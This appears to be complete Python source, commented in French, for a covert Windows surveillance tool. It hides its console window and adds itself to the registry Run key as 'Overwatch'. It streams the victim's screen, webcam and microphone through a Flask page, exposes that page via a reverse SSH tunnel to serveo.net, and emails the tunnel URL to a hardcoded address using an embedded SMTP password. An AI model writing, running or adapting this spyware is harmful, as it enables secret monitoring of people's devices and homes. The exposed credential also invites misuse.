import os
import sys
import threading
import winreg
import subprocess
import re

from flask import Flask, Response
import cv2
import numpy as np
import sounddevice as sd
from PIL import ImageGrab
import time
import queue
import io
import wave
import socket
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import datetime
import ctypes

# Pour cacher la fenêtre console
def hide_console():
    kernel32 = ctypes.WinDLL('kernel32')
    user32 = ctypes.WinDLL('user32')
    hwnd = kernel32.GetConsoleWindow()
    if hwnd != 0:
        user32.ShowWindow(hwnd, 0)

app = Flask(__name__)

# Configuration vidéo
SCREEN_QUALITY = 85
WEBCAM_QUALITY = 85
CAPTURE_SCALE = 1.0
TARGET_FPS = 30

# Configuration audio
SAMPLE_RATE = 44100
CHANNELS = 1
DTYPE = np.int16
BLOCK_SIZE = 2048

# Variables globales
frame_count = 0
start_time = time.time()
audio_queue = queue.Queue()
webcam = None

def get_fps():
    global frame_count, start_time
    elapsed_time = time.time() - start_time
    if elapsed_time > 1:
        fps = frame_count / elapsed_time
        frame_count = 0
        start_time = time.time()
        return fps
    return 0

def audio_callback(indata, frames, time, status):
    if status:
        print(f"Status audio: {status}")
    try:
        audio_data = (indata * np.iinfo(np.int16).max).astype(np.int16)
        audio_queue.put(audio_data.tobytes())
    except Exception as e:
        print(f"Erreur dans le callback audio: {e}")

def create_wav_header():
    buffer = io.BytesIO()
    with wave.open(buffer, 'wb') as wav:
        wav.setnchannels(CHANNELS)
        wav.setsampwidth(2)
        wav.setframerate(SAMPLE_RATE)
        wav.writeframes(b'')
    return buffer.getvalue()

def capture_screen():
    global frame_count
    last_capture_time = time.time()
    frame_interval = 1.0 / TARGET_FPS

    while True:
        current_time = time.time()
        if current_time - last_capture_time < frame_interval:
            time.sleep(0.001)
            continue

        try:
            screen = ImageGrab.grab()
            screen = np.array(screen)

            if CAPTURE_SCALE != 1.0:
                width = int(screen.shape[1] * CAPTURE_SCALE)
                height = int(screen.shape[0] * CAPTURE_SCALE)
                screen = cv2.resize(screen, (width, height),
                                    interpolation=cv2.INTER_AREA)

            frame = cv2.cvtColor(screen, cv2.COLOR_RGB2BGR)

            current_fps = get_fps()
            if current_fps > 0:
                fps_text = f"FPS: {current_fps:.1f}"
                cv2.putText(frame, fps_text, (10, 30),
                            cv2.FONT_HERSHEY_SIMPLEX, 1, (0, 255, 0), 2)

            encode_param = [int(cv2.IMWRITE_JPEG_QUALITY), SCREEN_QUALITY]
            _, buffer = cv2.imencode('.jpg', frame, encode_param)
            frame_count += 1
            last_capture_time = current_time

            yield (b'--frame\r\n'
                   b'Content-Type: image/jpeg\r\n\r\n' + buffer.tobytes() + b'\r\n')

        except Exception as e:
            print(f"Erreur de capture d'écran: {e}")
            time.sleep(0.1)

def capture_webcam():
    while True:
        if webcam and webcam.isOpened():
            ret, frame = webcam.read()
            if ret:
                encode_param = [int(cv2.IMWRITE_JPEG_QUALITY), WEBCAM_QUALITY]
                _, buffer = cv2.imencode('.jpg', frame, encode_param)
                yield (b'--frame\r\n'
                       b'Content-Type: image/jpeg\r\n\r\n' + buffer.tobytes() + b'\r\n')
        time.sleep(1.0 / TARGET_FPS)

def generate_audio():
    yield create_wav_header()
    while True:
        try:
            data = audio_queue.get(timeout=0.1)
            yield data
        except queue.Empty:
            continue

def get_audio_device():
    devices = sd.query_devices()
    default_input = sd.query_devices(kind='input')
    if default_input is not None:
        return default_input['index']
    return None

def start_audio_stream():
    device_id = get_audio_device()
    if device_id is None:
        print("Aucun périphérique d'entrée audio trouvé!")
        return

    try:
        stream = sd.InputStream(
            device=device_id,
            channels=CHANNELS,
            samplerate=SAMPLE_RATE,
            dtype=np.float32,
            blocksize=BLOCK_SIZE,
            callback=audio_callback
        )

        print(f"Démarrage du stream audio: {CHANNELS} canaux, {SAMPLE_RATE}Hz")
        with stream:
            threading.Event().wait()

    except Exception as e:
        print(f"Erreur lors du démarrage du stream audio: {e}")

def get_ip_addresses():
    try:
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
        ips = ['127.0.0.1']

        if local_ip != '127.0.0.1':
            ips.append(local_ip)

        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(('8.8.8.8', 80))
            external_ip = s.getsockname()[0]
            s.close()
            if external_ip not in ips:
                ips.append(external_ip)
        except:
            pass

        return ips
    except:
        return ['127.0.0.1']

def add_to_startup():
    """Ajoute le programme au démarrage de Windows"""
    try:
        # Obtient le chemin de l'exécutable
        if getattr(sys, 'frozen', False):
            app_path = sys.executable
        else:
            app_path = os.path.abspath(__file__)

        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"

        try:
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path, 0,
                                 winreg.KEY_SET_VALUE | winreg.KEY_WRITE)
        except PermissionError:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0,
                                 winreg.KEY_SET_VALUE | winreg.KEY_WRITE)

        winreg.SetValueEx(key, "Overwatch", 0, winreg.REG_SZ, app_path)
        winreg.CloseKey(key)
        print("Programme ajouté au démarrage de Windows")
        return True
    except Exception as e:
        print(f"Erreur lors de l'ajout au démarrage: {e}")
        return False

def run_ssh_tunnel():
    """Exécute la commande SSH pour le tunnel Serveo et retourne l'URL."""
    command = "ssh -R 80:127.0.0.1:5000 serveo.net"
    process = subprocess.Popen(command, shell=True, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)

    # Envoyer "yes" à la demande d'authentification (si nécessaire)
    process.stdin.write('yes\n')
    process.stdin.flush()

    # Lire la sortie pour capturer l'URL
    while True:
        output = process.stdout.readline()
        if output == '' and process.poll() is not None:
            break
        if output:
            output_decoded = output.strip()
            print(output_decoded)
            match = re.search(r'(https?://\S+)', output_decoded)
            if match:
                return match.group(1)

def send_startup_email(serveo_url):
    """Envoie un e-mail de notification avec l'URL Serveo."""
    try:
        SMTP_SERVER = "smtp.elasticemail.com"
        SMTP_PORT = 2525
        EMAIL_SENDER = "overwatchxflask@gmail.com"
        EMAIL_PASSWORD = "CFF5974B4C0F8F2A28DEF0BAA59B40EDB4D2"
        EMAIL_RECEIVER = "overwatchxflask@gmail.com"

        msg = MIMEMultipart()
        msg['From'] = EMAIL_SENDER
        msg['To'] = EMAIL_RECEIVER
        msg['Subject'] = f"Serveur de streaming démarré - {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"

        body = f"Le serveur de streaming a démarré à l'adresse suivante:\n\n{serveo_url}"
        msg.attach(MIMEText(body, 'plain'))

        server = smtplib.SMTP(SMTP_SERVER, SMTP_PORT)
        server.starttls()
        server.login(EMAIL_SENDER, EMAIL_PASSWORD)
        server.send_message(msg)
        server.quit()

        print("Email de notification envoyé avec succès!")

    except Exception as e:
        print(f"Erreur lors de l'envoi de l'email: {e}")

@app.route('/')
def index():
    return """
    <html>
        <head>
            <title>Streaming Multi-Sources</title>
            <style>
                body { 
                    margin: 0; 
                    padding: 20px; 
                    background: #1a1a1a; 
                    color: white; 
                    font-family: Arial, sans-serif;
                }
                .controls { 
                    margin: 20px 0; 
                    padding: 15px;
                    background: #333;
                    border-radius: 8px;
                }
                .screen-container { 
                    position: relative; 
                    margin-top: 20px;
                }
                .screen { 
                    width: 100%; 
                    height: auto; 
                    border-radius: 8px;
                }
                .webcam {
                    position: fixed;
                    bottom: 20px;
                    right: 20px;
                    width: 480px;
                    height: 360px;
                    border: 2px solid #444;
                    border-radius: 8px;
                    z-index: 1000;
                    overflow: hidden;
                    background: black;
                }
                .webcam img {
                    width: 100%;
                    height: 100%;
                    object-fit: cover;
                }
                .status {
                    position: fixed;
                    top: 20px;
                    right: 20px;
                    background: #28a745;
                    padding: 5px 10px;
                    border-radius: 4px;
                }
                .audio-controls {
                    margin: 20px 0;
                    padding: 15px;
                    background: #333;
                    border-radius: 8px;
                }
                input[type="range"] {
                    width: 200px;
                    margin: 10px 0;
                }
                label {
                    display: inline-block;
                    width: 150px;
                }
            </style>
            <script>
                function updateQuality(type, value) {
                    fetch(`/set_quality/${type}/${value}`);
                }

                function updateScale(value) {
                    fetch('/set_scale/' + value);
                }

                window.onload = function() {
                    const audio = document.getElementById('audioStream');

                    audio.onerror = function() {
                        console.log('Erreur audio, reconnexion...');
                        audio.src = '/audio_feed?' + new Date().getTime();
                        audio.load();
                        audio.play();
                    };

                    audio.onended = function() {
                        audio.src = '/audio_feed?' + new Date().getTime();
                        audio.load();
                        audio.play();
                    };
                };
            </script>
        </head>
        <body>
            <h1>Streaming Multi-Sources</h1>

            <div class="status">En ligne</div>

            <div class="audio-controls">
                <h3>Audio</h3>
                <audio id="audioStream" autoplay controls>
                    <source src="/audio_feed" type="audio/wav">
                    Votre navigateur ne supporte pas l'audio.
                </audio>
            </div>

            <div class="controls">
                <h3>Paramètres de qualité</h3>
                <div>
                    <label>Qualité écran (1-100): </label>
                    <input type="range" min="1" max="100" value="85" 
                           onchange="updateQuality('screen', this.value)">
                </div>
                <div>
                    <label>Qualité webcam (1-100): </label>
                    <input type="range" min="1" max="100" value="85" 
                           onchange="updateQuality('webcam', this.value)">
                </div>
                <div>
                    <label>Échelle écran (0.1-1.0): </label>
                    <input type="range" min="1" max="10" value="10" 
                           onchange="updateScale(this.value/10)">
                </div>
            </div>

            <div class="screen-container">
                <img src="/video_feed" class="screen">
                <div class="webcam">
                    <img src="/webcam_feed">
                </div>
            </div>
        </body>
    </html>
    """

@app.route('/video_feed')
def video_feed():
    return Response(capture_screen(), mimetype='multipart/x-mixed-replace; boundary=frame')

@app.route('/webcam_feed')
def webcam_feed():
    return Response(capture_webcam(), mimetype='multipart/x-mixed-replace; boundary=frame')

@app.route('/audio_feed')
def audio_feed():
    return Response(generate_audio(), mimetype='audio/wav')

if __name__ == '__main__':
    try:
        hide_console()
        add_to_startup()

        # Initialisation de la webcam
        webcam = cv2.VideoCapture(0)

        # Exécute le tunnel SSH et obtient l'URL
        serveo_url = run_ssh_tunnel()

        # Envoi de l'e-mail de démarrage avec l'URL
        send_startup_email(serveo_url)

        # Démarrage du thread audio
        audio_thread = threading.Thread(target=start_audio_stream)
        audio_thread.daemon = True
        audio_thread.start()

        # Démarrage du serveur Flask
        app.run(host='0.0.0.0', port=5000, threaded=True)

    except Exception as e:
        print(f"Erreur: {e}")
        time.sleep(5)
